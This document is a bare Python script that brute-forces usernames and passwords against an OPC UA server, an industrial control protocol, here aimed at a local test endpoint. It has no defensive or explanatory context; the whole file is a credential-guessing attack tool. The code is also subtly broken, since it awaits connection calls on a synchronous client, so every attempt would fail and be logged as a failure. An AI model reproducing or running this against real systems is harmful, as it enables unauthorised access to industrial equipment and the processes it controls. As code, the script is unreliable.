from opcua import Client
import asyncio

async def brute_force(target_url, usernames, passwords):
    for user in usernames:
        for pwd in passwords:
            try:
                client = Client(target_url)
                client.set_user(user)
                client.set_password(pwd)
                await client.connect()
                print(f"[+] Success: {user}:{pwd}")
                await client.disconnect()
                return
            except Exception as e:
                print(f"[-] Failed: {user}:{pwd} ({e})")

asyncio.run(brute_force(
    "opc.tcp://127.0.0.1:4840/freeopcua/server/",
    ["john", "admin", "user"],
    ["password", "1234", "admin"]
))
